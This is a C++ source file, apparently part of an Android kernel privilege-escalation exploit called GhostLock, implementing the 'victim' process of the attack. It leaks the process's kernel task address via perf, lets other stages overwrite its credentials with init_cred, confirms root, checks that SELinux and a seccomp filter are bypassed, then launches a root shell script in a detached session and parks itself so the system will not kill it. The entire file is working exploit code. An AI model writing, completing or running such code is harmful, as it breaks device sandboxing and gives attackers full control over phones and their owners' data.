/*
 * GhostLock — victim process protocol: spawn, command pipe loop, root handoff.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "session/victim_process.hpp"

#include "attack/ops.hpp"
#include "support/native_resource.hpp"

#include <array>

#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_VICTIM_SECCOMP)
#include <linux/filter.h>
#include <linux/seccomp.h>
#endif

namespace ghostlock::session::victim {
    /* rooted exits kfree the static init_cred (w2 stores it with no
 * get_cred). park forever, oom_score_adj -1000 so lmkd skips us. */
    static void park_child_process_forever(void) {
        support::UniqueFd adj(open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC));
        if (adj.valid()) {
            const char value[] = "-1000";
            (void) write(adj.get(), value, sizeof(value) - 1);
        }
        for (;;) pause();
    }

    static void child_main(VictimContext &p) {
        p.task_read.reset();
        p.cmd_write.reset();
        p.uid_read.reset();
#if defined(GHOSTLOCK_ARM32)
        /* Become a session leader while fork still guarantees that we are not
         * a process-group leader. A parked victim in adb's session keeps the
         * Android shell transport open even after stdio is moved to /dev/null. */
        if (setsid() < 0) setpgid(0, 0);
#else
        setpgid(0, 0); /* own group; the parent kills the whole tree on timeout */
#endif
        fcntl(p.uid_write.get(), F_SETFD, FD_CLOEXEC); /* keep the probe pipe out of the
                                          * root shell / ksud chain */
        prctl(PR_SET_NAME, "ghostleaf_0123456789");
        /* a real leak reproduces, a fluke vote winner does not. w2 writes to
     * this address, so two runs must agree or the leak is discarded. */
        attack::PerfTaskLeak my_leak = attack::perf_find_task_leak();
        uintptr_t my_task = my_leak.task;
        int32_t leak_agreed = 0;
        for (int32_t i = 0; i < 2 && my_task; i++) {
            attack::PerfTaskLeak again = attack::perf_find_task_leak();
            bool thread_info_agrees = true;
#if defined(GHOSTLOCK_ARM32)
            thread_info_agrees = my_leak.thread_info != 0 &&
                again.thread_info == my_leak.thread_info;
#endif
            if (again.task == my_task && thread_info_agrees) {
                leak_agreed = 1;
                break;
            }
            my_leak = again;
            my_task = again.task;
        }
        if (!leak_agreed) {
            my_task = 0;
            my_leak.task = 0;
            my_leak.thread_info = 0;
        }
        write(p.task_write.get(), &my_leak, sizeof(my_leak));
        p.task_write.reset();
        if (!my_task) _exit(1);
#if defined(GHOSTLOCK_ARM32) && defined(GHOSTLOCK_DIAG_VICTIM_SECCOMP)
        /* Keep the exploit/adjtime parent unfiltered. Only this already-leaked
         * victim gets a real Seccomp2 baseline before W2/W3. */
        struct sock_filter w3_filter_instructions[] = {
            BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
            BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, __NR_finit_module, 0, 1),
            BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_THREAD),
            BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
        };
        struct sock_fprog w3_filter = {
            .len = static_cast<unsigned short>(
                sizeof(w3_filter_instructions) / sizeof(w3_filter_instructions[0])),
            .filter = w3_filter_instructions,
        };
        if (prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) != 0 ||
            prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, &w3_filter) != 0) {
            pr_warning("ARM32 diagnostic victim seccomp setup failed errno=%d\n", errno);
            _exit(1);
        }
        pr_info("ARM32 diagnostic victim seccomp=%d nnp=%d\n",
                prctl(PR_GET_SECCOMP, 0, 0, 0, 0),
                prctl(PR_GET_NO_NEW_PRIVS, 0, 0, 0, 0));
#endif
        char cmd;
        while (read(p.cmd_read.get(), &cmd, 1) == 1) {
            if (cmd == 'C') {
                uint32_t uid = getuid();
                write(p.uid_write.get(), &uid, sizeof(uid));
            } else if (cmd == 'F') {
                /* Forked finit_module probe after W3 cleared TIF_SECCOMP and
             * seccomp.mode: mode==2 re-arms TIF_SECCOMP on fork (probe hits the
             * filter); mode==0 lets it run filter-free to a normal errno. Forked
             * so SIGSYS costs only this. */
                uint32_t code = 0xffffffff;
                int32_t probe_pipe[2];
                if (pipe(probe_pipe) == 0) {
                    pid_t probe = fork();
                    if (probe == 0) {
                        close(probe_pipe[0]);
                        /* Forked probe: keep default SIGSYS so the filter kills it. */
                        signal(SIGSYS, SIG_DFL);
                        errno = 0;
                        long r = syscall(__NR_finit_module, 0, 0, 0);
                        uint32_t out = (r == 0) ? 0 : static_cast<uint32_t>errno;
                        ssize_t nw = write(probe_pipe[1], &out, sizeof(out));
                        (void) nw;
                        _exit(0);
                    }
                    close(probe_pipe[1]);
                    int32_t st = 0;
                    if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
                        ssize_t nr = read(probe_pipe[0], &code, sizeof(code));
                        if (nr != static_cast<ssize_t>(sizeof(code))) code = 0xfffffffe;
                    } else {
                        code = 0xfffffffd; /* probe killed by a signal (SIGSYS) */
                    }
                    close(probe_pipe[0]);
                }
                write(p.uid_write.get(), &code, sizeof(code));
            } else if (cmd == 'M') {
                /* Report comm length + first byte to tell which side a leaf=1 write
             * landed: comm "ghostleaf_012345" zeroed at [target] reads len 0, at
             * [target+8] len 8, untouched len 15. */
                std::array < char, 24 > comm{};
                support::UniqueFd cf(open("/proc/self/comm", O_RDONLY | O_CLOEXEC));
                if (cf.valid()) {
                    const ssize_t n = read(cf.get(), comm.data(), comm.size() - 1);
                    (void) n;
                }
                size_t len = strlen(comm.data());
                while (len > 0 && comm[len - 1] == '\n') {
                    comm[len - 1] = 0;
                    len--;
                }
                uint32_t report =
                        (static_cast<uint32_t>(len) << 8) | static_cast<uint32_t>(static_cast<unsigned char>(comm[0]));
                write(p.uid_write.get(), &report, sizeof(report));
            } else if (cmd == 'P') {
                /* w2 rooted this task; park */
                p.cmd_read.reset();
                p.uid_write.reset();
                park_child_process_forever();
            } else if (cmd == 'G' || cmd == 'X') {
                pr_info("handoff: root script path=%s\n", (config::runtime_config_snapshot().root_script_path.c_str()));
                break;
            }
        }
        p.cmd_read.reset();
        if (getuid() != 0) {
            p.uid_write.reset();
            _exit(1);
        }
        /* Don't leak app-side fds into the root shell chain: ksud/zygisk
     * daemons must not keep their write ends open. */
        /* Every live descriptor above stdio must not leak into the exec chain,
         * however high the soft limit goes; the old 1024 cutoff missed the
         * descriptors the spray opens past it. */
        int32_t fd_limit = 1024;
        struct rlimit nofile_limit{};
        if (getrlimit(RLIMIT_NOFILE, &nofile_limit) == 0 &&
            nofile_limit.rlim_cur != RLIM_INFINITY &&
            nofile_limit.rlim_cur <= static_cast<rlim_t>(1048576)) {
            fd_limit = static_cast<int32_t>(nofile_limit.rlim_cur);
        }
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            int32_t fl = fcntl(fd, F_GETFD);
            if (fl >= 0) fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
        }
        /* Pin the path in a stack buffer before fork/exec. The RuntimeConfig path
     * is now std::string-owned; passing its heap pointer straight into execl()
     * failed with EFAULT at the kernel boundary even though userspace could
     * print it, so the exec path must travel in process-stable stack storage. */
        std::array < char, 320 > script_path{};
        snprintf(script_path.data(), script_path.size(), "%s",
                 config::runtime_config_snapshot().root_script_path.c_str());
        pid_t worker = fork();
        if (worker == 0) {
            /* Detach into a brand-new session: the independent root shell owns the
         * whole chain (ksud late-load + module watch) and must survive the
         * exploit parent killing this group on timeout. */
            if (setsid() < 0) _exit(1);
            errno = 0;
            support::UniqueFd probe(open(script_path.data(), O_RDONLY | O_CLOEXEC));
            pr_info("handoff: script open fd=%d errno=%d path=%s\n", probe.get(), errno,
                    script_path.data());
            execl("/system/bin/sh", "sh", script_path.data(),
                  static_cast<char *>(nullptr));
            pr_warning("execl root script failed path=%s errno=%d\n",
                       script_path.data(), errno);
            _exit(1);
        }
        pr_info("handoff: root shell worker pid=%d\n", worker);
#if defined(GHOSTLOCK_ARM32)
        /* The raw-init_cred victim must remain parked, but keeping adb's stdout
         * and stderr open makes an otherwise completed shell invocation wait
         * forever for EOF. Detach only the parked ARM32 victim; the short-lived
         * root worker has already opened the script and keeps its own logging. */
        support::UniqueFd null_fd(open("/dev/null", O_RDWR | O_CLOEXEC));
        if (null_fd.valid()) {
            (void) dup2(null_fd.get(), STDIN_FILENO);
            (void) dup2(null_fd.get(), STDOUT_FILENO);
            (void) dup2(null_fd.get(), STDERR_FILENO);
        }
        null_fd.reset();
        /* reserve_standard_io() keeps high-fd duplicates of adb's socket for
         * pselect. They survive fork and FD_CLOEXEC is useless in this parked,
         * non-exec victim, so close every remaining descriptor outright. */
        for (int32_t fd = 3; fd < fd_limit; fd++) (void) close(fd);
#endif
        if (worker < 0) {
            pr_warning("fork() for root shell failed errno=%d; parking rooted child\n", errno);
            p.uid_write.reset();
            park_child_process_forever();
        }
        /* the worker holds a fresh cred copy; this task holds the raw init_cred */
        p.uid_write.reset();
        park_child_process_forever();
    }

    static pid_t spawn_child(VictimContext &p) {
        std::array<int32_t, 2> p1{}, p2{}, p3{};
        if (pipe(p1.data()) < 0 || pipe(p2.data()) < 0 || pipe(p3.data()) < 0) return -1;
        p.task_read.reset(p1[0]);
        p.task_write.reset(p1[1]);
        p.cmd_read.reset(p2[0]);
        p.cmd_write.reset(p2[1]);
        p.uid_read.reset(p3[0]);
        p.uid_write.reset(p3[1]);
        pid_t child = fork();
        if (child < 0) return -1;
        if (child == 0) {
            child_main(p);
            _exit(1);
        }
        p.task_write.reset();
        p.cmd_read.reset();
        p.uid_write.reset();
        p.set_child(child);
        return child;
    }

    /* Fork the victim and read back the task pointer perf leaked. */
    std::optional<VictimSpawn> spawn_victim(VictimContext &p) {
        pid_t child = spawn_child(p);
        if (child < 0) return std::nullopt;
        attack::PerfTaskLeak leaked{};
        ssize_t nr = read(p.task_read.get(), &leaked, sizeof(leaked));
        p.task_read.reset();
        if (nr != static_cast<ssize_t>(sizeof(leaked))) return VictimSpawn{child, 0, 0};
        return VictimSpawn{child, leaked.task, leaked.thread_info};
    }

    int32_t verify_selinux_stage(void *context) {
        (void) context;
        if (!attack::check_selinux_off()) return 0;
        pr_success("SELinux permissive\n");
        return 1;
    }

    int32_t verify_w2_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "C", 1) != 1) return 0;

        uint32_t child_uid = 9999;
        if (read(stage->pipes.uid_read.get(), &child_uid, sizeof(child_uid)) !=
            static_cast<ssize_t>(sizeof(child_uid))) {
            return 0;
        }
        pr_info("child uid = %u\n", child_uid);
        if (child_uid != 0) return 0;
        pr_success("child is root!\n");
        return 1;
    }

    int32_t verify_seccomp_probe_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "F", 1) != 1) return 0;

        uint32_t code = 0;
        if (read(stage->pipes.uid_read.get(), &code, sizeof(code)) !=
            static_cast<ssize_t>(sizeof(code))) {
            return 0;
        }
        pr_info("seccomp finit_module probe = 0x%x\n", code);
        /* SIGSYS (0xfffffffd) = filter kills; EPERM/ENOSYS = its RET_ERRNO actions.
     * With init_cred + permissive SELinux a real probe fails with a normal
     * errno instead. */
        if (code == 0xfffffffd || code == 0xfffffffe || code == 0xffffffff ||
            code == 1 || code == 38) {
            return 0;
        }
        pr_success("child seccomp filter bypassed (finit_module errno=%u)\n", code);
        return 1;
    }

    int32_t verify_leaf_dir_stage(void *context) {
        auto *stage = static_cast<struct w3_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "M", 1) != 1) return 0;

        uint32_t report = 0;
        if (read(stage->pipes.uid_read.get(), &report, sizeof(report)) !=
            static_cast<ssize_t>(sizeof(report))) {
            return 0;
        }
        size_t len = (report >> 8) & 0xff;
        unsigned char c0 = static_cast<unsigned char>(report & 0xff);
        pr_info("leaf dir probe comm_len=%u comm[0]=%02x\n", (unsigned) len, c0);
        if (len == 8) {
            stage->leaf_to_target8 = 1;
            pr_info("leaf=1 write lands on [target+8]\n");
            return 1;
        }
        if (len == 0) {
            stage->leaf_to_target8 = 0;
            pr_info("leaf=1 write lands on [target]\n");
            return 1;
        }
        if (len == 15) {
            pr_warning("leaf dir probe: comm untouched (write missed the comm field)\n");
            return 0;
        }
        pr_warning("leaf dir probe ambiguous (len=%u c0=%02x)\n", (unsigned) len, c0);
        return 0;
    }
} // namespace ghostlock::session::victim
